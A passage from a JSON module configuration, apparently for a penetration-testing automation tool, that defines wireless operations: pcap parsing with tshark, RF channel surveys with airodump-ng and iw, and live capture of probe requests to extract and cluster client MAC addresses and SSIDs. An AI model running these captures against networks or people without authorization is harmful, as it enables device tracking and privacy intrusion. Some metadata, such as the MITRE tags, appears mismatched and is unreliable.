            "wlan.fc.type_subtype==8",
            "-z",
            "io,stat,0",
            "-q"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "medium",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Probe Request Extract",
          "label": "Probe Request Extract",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_packet_analysis_probe_request_extract_tshark.txt",
          "inputs": [
            {
              "key": "pcap",
              "type": "text",
              "required": false,
              "default": "",
              "help": "pcap"
            }
          ],
          "runner": "script",
          "binary": "tshark",
          "args": [
            "-r",
            "{pcap}",
            "-Y",
            "wlan.fc.type_subtype==4",
            "-T",
            "fields",
            "-e",
            "wlan.sa",
            "-e",
            "wlan.ssid"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "medium",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Mgmt Frame Raw Dump",
          "label": "Mgmt Frame Raw Dump",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_packet_analysis_mgmt_frame_raw_dump_tcpdump.txt",
          "inputs": [
            {
              "key": "pcap",
              "type": "text",
              "required": false,
              "default": "",
              "help": "pcap"
            }
          ],
          "runner": "script",
          "binary": "tcpdump",
          "args": [
            "-r",
            "{pcap}",
            "-nn",
            "-e",
            "-c",
            "500",
            "type mgt"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "medium",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Pcap Structure Verify",
          "label": "Pcap Structure Verify",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_packet_analysis_pcap_structure_verify_aircrack_ng.txt",
          "inputs": [
            {
              "key": "pcap",
              "type": "text",
              "required": false,
              "default": "",
              "help": "pcap"
            }
          ],
          "runner": "script",
          "binary": "aircrack-ng",
          "args": [
            "--check",
            "{pcap}"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "medium",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Retransmission Hunt",
          "label": "Retransmission Hunt",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_packet_analysis_retransmission_hunt_grep.txt",
          "inputs": [
            {
              "key": "pcap",
              "type": "text",
              "required": false,
              "default": "",
              "help": "pcap"
            }
          ],
          "runner": "script",
          "binary": "grep",
          "args": [
            "-c",
            "retrans",
            "{artifacts}/analysis/tshark_io.txt"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "medium",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Frame Type Histogram",
          "label": "Frame Type Histogram",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_packet_analysis_frame_type_histogram_python3.txt",
          "inputs": [
            {
              "key": "pcap",
              "type": "text",
              "required": false,
              "default": "",
              "help": "pcap"
            }
          ],
          "runner": "script",
          "binary": "python3",
          "args": [
            "frame_hist.py",
            "--in",
            "{pcap}",
            "--out",
            "{artifacts}/analysis/hist.json"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "medium",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Cipher Suite Extract",
          "label": "Cipher Suite Extract",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_packet_analysis_cipher_suite_extract_tshark.txt",
          "inputs": [
            {
              "key": "pcap",
              "type": "text",
              "required": false,
              "default": "",
              "help": "pcap"
            }
          ],
          "runner": "script",
          "binary": "tshark",
          "args": [
            "-r",
            "{pcap}",
            "-T",
            "fields",
            "-e",
            "wlan.rsn.pcs",
            "-Y",
            "wlan.fc.type_subtype==8"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "medium",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Vendor Ie Hunt",
          "label": "Vendor Ie Hunt",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_packet_analysis_vendor_ie_hunt_tshark.txt",
          "inputs": [
            {
              "key": "pcap",
              "type": "text",
              "required": false,
              "default": "",
              "help": "pcap"
            }
          ],
          "runner": "script",
          "binary": "tshark",
          "args": [
            "-r",
            "{pcap}",
            "-T",
            "fields",
            "-e",
            "wlan.tag.vendor.oui.type",
            "-Y",
            "wlan.fc.type_subtype==8"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "medium",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Frame Count Tally",
          "label": "Frame Count Tally",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_packet_analysis_frame_count_tally_wc.txt",
          "inputs": [
            {
              "key": "pcap",
              "type": "text",
              "required": false,
              "default": "",
              "help": "pcap"
            }
          ],
          "runner": "script",
          "binary": "wc",
          "args": [
            "-l",
            "{artifacts}/analysis/frames.txt"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "medium",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Client Mac Dedup",
          "label": "Client Mac Dedup",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_packet_analysis_client_mac_dedup_sort.txt",
          "inputs": [
            {
              "key": "pcap",
              "type": "text",
              "required": false,
              "default": "",
              "help": "pcap"
            }
          ],
          "runner": "script",
          "binary": "sort",
          "args": [
            "-u",
            "{artifacts}/analysis/clients.txt"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "medium",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Analysis Cap Verify",
          "label": "Analysis Cap Verify",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_packet_analysis_analysis_cap_verify_file.txt",
          "inputs": [
            {
              "key": "pcap",
              "type": "text",
              "required": false,
              "default": "",
              "help": "pcap"
            }
          ],
          "runner": "script",
          "binary": "file",
          "args": [
            "{pcap}"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "medium",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Analysis Hash Snapshot",
          "label": "Analysis Hash Snapshot",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_packet_analysis_analysis_hash_snapshot_sha256sum.txt",
          "inputs": [
            {
              "key": "pcap",
              "type": "text",
              "required": false,
              "default": "",
              "help": "pcap"
            }
          ],
          "runner": "script",
          "binary": "sha256sum",
          "args": [
            "{pcap}"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "medium",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Io Stats Review",
          "label": "Io Stats Review",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_packet_analysis_io_stats_review_cat.txt",
          "inputs": [
            {
              "key": "pcap",
              "type": "text",
              "required": false,
              "default": "",
              "help": "pcap"
            }
          ],
          "runner": "script",
          "binary": "cat",
          "args": [
            "{artifacts}/analysis/tshark_io.txt"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "medium",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Deauth Flood Detection",
          "label": "Deauth Flood Detection",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_packet_analysis_deauth_flood_detection_tshark.txt",
          "inputs": [
            {
              "key": "pcap",
              "type": "text",
              "required": false,
              "default": "",
              "help": "pcap"
            }
          ],
          "runner": "script",
          "binary": "tshark",
          "args": [
            "-r",
            "{pcap}",
            "-Y",
            "wlan.fc.type_subtype==12",
            "-z",
            "io,stat,1",
            "-q"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "medium",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Packet Report Build",
          "label": "Packet Report Build",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_packet_analysis_packet_report_build_python3.txt",
          "inputs": [
            {
              "key": "pcap",
              "type": "text",
              "required": false,
              "default": "",
              "help": "pcap"
            }
          ],
          "runner": "script",
          "binary": "python3",
          "args": [
            "packet_report.py",
            "--in",
            "{artifacts}/analysis/",
            "--out",
            "{artifacts}/packet_report.json"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "medium",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Channel Utilization Stats",
          "label": "Channel Utilization Stats",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_packet_analysis_channel_utilization_stats_tshark.txt",
          "inputs": [
            {
              "key": "pcap",
              "type": "text",
              "required": false,
              "default": "",
              "help": "pcap"
            }
          ],
          "runner": "script",
          "binary": "tshark",
          "args": [
            "-r",
            "{pcap}",
            "-T",
            "fields",
            "-e",
            "radiotap.channel.freq",
            "-c",
            "1000"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "medium",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Anomaly Score Compute",
          "label": "Anomaly Score Compute",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_packet_analysis_anomaly_score_compute_python3.txt",
          "inputs": [
            {
              "key": "pcap",
              "type": "text",
              "required": false,
              "default": "",
              "help": "pcap"
            }
          ],
          "runner": "script",
          "binary": "python3",
          "args": [
            "anomaly_score.py",
            "--in",
            "{artifacts}/analysis/hist.json"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "medium",
          "opsec_safe": false,
          "idempotent": true
        }
      ]
    },
    {
      "id": "wireless.spectrum-survey",
      "phase": "wireless",
      "label": "SPECTRUM SURVEY",
      "summary": "RF spectrum and channel utilization survey",
      "risk": "R2",
      "noise": "medium",
      "mitre": [
        "T1552.004"
      ],
      "platforms": [
        "linux"
      ],
      "privileges": [
        "none"
      ],
      "network": true,
      "parser": "lines",
      "timeout": 900,
      "opsec_safe": false,
      "schema": 3,
      "requires_artifacts": [],
      "provides": [
        "asset:ap"
      ],
      "inputs": [
        {
          "key": "iface",
          "type": "text",
          "required": false,
          "default": "wlan0mon"
        }
      ],
      "operations": [
        {
          "name": "2g Band Survey",
          "label": "2g Band Survey",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_spectrum_survey_2g_band_survey_airodump_ng.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            }
          ],
          "runner": "script",
          "binary": "airodump-ng",
          "args": [
            "{iface}",
            "--band",
            "b",
            "--write",
            "{artifacts}/spec/survey_2g"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "medium",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "5g Band Survey",
          "label": "5g Band Survey",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_spectrum_survey_5g_band_survey_airodump_ng.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            }
          ],
          "runner": "script",
          "binary": "airodump-ng",
          "args": [
            "{iface}",
            "--band",
            "a",
            "--write",
            "{artifacts}/spec/survey_5g"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "medium",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Survey Dump Channel",
          "label": "Survey Dump Channel",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_spectrum_survey_survey_dump_channel_iw.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            }
          ],
          "runner": "script",
          "binary": "iw",
          "args": [
            "dev",
            "{iface}",
            "survey",
            "dump"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "medium",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Freq Usage Pull",
          "label": "Freq Usage Pull",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_spectrum_survey_freq_usage_pull_iw.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            }
          ],
          "runner": "script",
          "binary": "iw",
          "args": [
            "phy",
            "freq",
            "info"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "medium",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Rtl Sdr Iq Capture",
          "label": "Rtl Sdr Iq Capture",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_spectrum_survey_rtl_sdr_iq_capture_python3.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            }
          ],
          "runner": "script",
          "binary": "python3",
          "args": [
            "rtl_capture.py",
            "--freq",
            "2437000000",
            "--samples",
            "1000000",
            "--out",
            "{artifacts}/spec/iq.bin"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "medium",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Fft Spectrum Compute",
          "label": "Fft Spectrum Compute",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_spectrum_survey_fft_spectrum_compute_python3.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            }
          ],
          "runner": "script",
          "binary": "python3",
          "args": [
            "fft_analyze.py",
            "--in",
            "{artifacts}/spec/iq.bin",
            "--out",
            "{artifacts}/spec/fft.json"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "medium",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Freq Offset Calibrate",
          "label": "Freq Offset Calibrate",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_spectrum_survey_freq_offset_calibrate_kalibrate_rtl.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            }
          ],
          "runner": "script",
          "binary": "kalibrate-rtl",
          "args": [
            "-s",
            "2437",
            "-g",
            "40"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "medium",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Busy Channel Extract",
          "label": "Busy Channel Extract",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_spectrum_survey_busy_channel_extract_grep.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            }
          ],
          "runner": "script",
          "binary": "grep",
          "args": [
            "-iE",
            "busy|noise|time.*busy",
            "{artifacts}/spec/survey.txt"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "medium",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Channel Util Sort",
          "label": "Channel Util Sort",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_spectrum_survey_channel_util_sort_sort.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            }
          ],
          "runner": "script",
          "binary": "sort",
          "args": [
            "-k",
            "2",
            "-r",
            "{artifacts}/spec/util.txt"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "medium",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Ap Per Channel Count",
          "label": "Ap Per Channel Count",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_spectrum_survey_ap_per_channel_count_wc.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            }
          ],
          "runner": "script",
          "binary": "wc",
          "args": [
            "-l",
            "{artifacts}/spec/ch_aps.txt"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "medium",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Iq Artifact Verify",
          "label": "Iq Artifact Verify",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_spectrum_survey_iq_artifact_verify_file.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            }
          ],
          "runner": "script",
          "binary": "file",
          "args": [
            "{artifacts}/spec/iq.bin"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "medium",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Spec Evidence Hash",
          "label": "Spec Evidence Hash",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_spectrum_survey_spec_evidence_hash_sha256sum.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            }
          ],
          "runner": "script",
          "binary": "sha256sum",
          "args": [
            "{artifacts}/spec/fft.json"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "medium",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Overlap Detector",
          "label": "Overlap Detector",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_spectrum_survey_overlap_detector_python3.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            }
          ],
          "runner": "script",
          "binary": "python3",
          "args": [
            "channel_overlap.py",
            "--in",
            "{artifacts}/spec/survey_2g-01.csv"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "medium",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Survey Csv Review",
          "label": "Survey Csv Review",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_spectrum_survey_survey_csv_review_cat.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            }
          ],
          "runner": "script",
          "binary": "cat",
          "args": [
            "{artifacts}/spec/survey_5g-01.csv"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "medium",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Spectrum Report Build",
          "label": "Spectrum Report Build",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_spectrum_survey_spectrum_report_build_python3.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            }
          ],
          "runner": "script",
          "binary": "python3",
          "args": [
            "spec_report.py",
            "--in",
            "{artifacts}/spec/",
            "--out",
            "{artifacts}/spec_report.json"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "medium",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Tx Power Check",
          "label": "Tx Power Check",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_spectrum_survey_tx_power_check_iw.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            }
          ],
          "runner": "script",
          "binary": "iw",
          "args": [
            "dev",
            "{iface}",
            "get",
            "txpower"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "medium",
          "opsec_safe": false,
          "idempotent": true
        }
      ]
    },
    {
      "id": "wireless.probe-privacy",
      "phase": "wireless",
      "label": "PROBE PRIVACY",
      "summary": "Probe request privacy leakage and client tracking assessment",
      "risk": "R2",
      "noise": "medium",
      "mitre": [
        "T1552.004"
      ],
      "platforms": [
        "linux"
      ],
      "privileges": [
        "none"
      ],
      "network": true,
      "parser": "lines",
      "timeout": 900,
      "opsec_safe": false,
      "schema": 3,
      "requires_artifacts": [],
      "provides": [
        "asset:ap"
      ],
      "inputs": [
        {
          "key": "iface",
          "type": "text",
          "required": false,
          "default": "wlan0mon"
        }
      ],
      "operations": [
        {
          "name": "Probe Request Capture",
          "label": "Probe Request Capture",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_probe_privacy_probe_request_capture_tcpdump.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            }
          ],
          "runner": "script",
          "binary": "tcpdump",
          "args": [
            "-i",
            "{iface}",
            "-nn",
            "-w",
            "{artifacts}/probe/probes.pcap",
            "-c",
            "3000",
            "type mgt subtype probe-req"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "medium",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Probe Ssid Extract",
          "label": "Probe Ssid Extract",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_probe_privacy_probe_ssid_extract_tshark.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            }
          ],
          "runner": "script",
          "binary": "tshark",
          "args": [
            "-r",
            "{artifacts}/probe/probes.pcap",
            "-T",
            "fields",
            "-e",
            "wlan.sa",
            "-e",
            "wlan.ssid",
            "-Y",
            "wlan.fc.type_subtype==4"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "medium",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Randomized Mac Flag",
          "label": "Randomized Mac Flag",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_probe_privacy_randomized_mac_flag_tshark.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            }
          ],
          "runner": "script",
          "binary": "tshark",
          "args": [
            "-r",
            "{artifacts}/probe/probes.pcap",
            "-T",
            "fields",
            "-e",
            "wlan.sa",
            "-e",
            "wlan.wlan_sec",
            "-Y",
            "wlan.fc.type_subtype==4"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "medium",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Oui Vendor Map",
          "label": "Oui Vendor Map",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_probe_privacy_oui_vendor_map_python3.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            }
          ],
          "runner": "script",
          "binary": "python3",
          "args": [
            "oui_map.py",
            "--in",
            "{artifacts}/probe/probes.pcap",
            "--out",
            "{artifacts}/probe/vendors.json"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "medium",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Wildcard Probe Hunt",
          "label": "Wildcard Probe Hunt",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_probe_privacy_wildcard_probe_hunt_grep.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            }
          ],
          "runner": "script",
          "binary": "grep",
          "args": [
            "-iE",
            "length:0|broadcast",
            "{artifacts}/probe/ssids.txt"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "medium",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Probe Client Dedup",
          "label": "Probe Client Dedup",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_probe_privacy_probe_client_dedup_sort.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            }
          ],
          "runner": "script",
          "binary": "sort",
          "args": [
            "-u",
            "{artifacts}/probe/clients.txt"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "medium",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Probe Client Count",
          "label": "Probe Client Count",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_probe_privacy_probe_client_count_wc.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            }
          ],
          "runner": "script",
          "binary": "wc",
          "args": [
            "-l",
            "{artifacts}/probe/clients.txt"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "medium",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Probe Cluster Build",
          "label": "Probe Cluster Build",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_probe_privacy_probe_cluster_build_python3.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            }
          ],
          "runner": "script",
          "binary": "python3",
          "args": [
            "probe_cluster.py",
            "--in",
            "{artifacts}/probe/probes.pcap",
            "--out",
            "{artifacts}/probe/clusters.json"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "medium",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Probe Station Monitor",
          "label": "Probe Station Monitor",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_probe_privacy_probe_station_monitor_airodump_ng.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            }
          ],
          "runner": "script",
          "binary": "airodump-ng",
          "args": [
            "{iface}",
            "--write",
            "{artifacts}/probe/stations",
            "--output-format",
            "csv"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "medium",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Rsn Cap Privacy Check",
          "label": "Rsn Cap Privacy Check",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_probe_privacy_rsn_cap_privacy_check_tshark.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            }
          ],
          "runner": "script",
          "binary": "tshark",
          "args": [
            "-r",
            "{artifacts}/probe/probes.pcap",
            "-T",
            "fields",
            "-e",
            "wlan.rsn.capabilities",
            "-c",
            "100"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "medium",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Probe Cap Verify",
          "label": "Probe Cap Verify",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_probe_privacy_probe_cap_verify_file.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            }
          ],
          "runner": "script",
          "binary": "file",
          "args": [
            "{artifacts}/probe/probes.pcap"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "medium",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Probe Evidence Hash",
          "label": "Probe Evidence Hash",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_probe_privacy_probe_evidence_hash_sha256sum.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            }
          ],
          "runner": "script",
          "binary": "sha256sum",
          "args": [
            "{artifacts}/probe/clusters.json"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
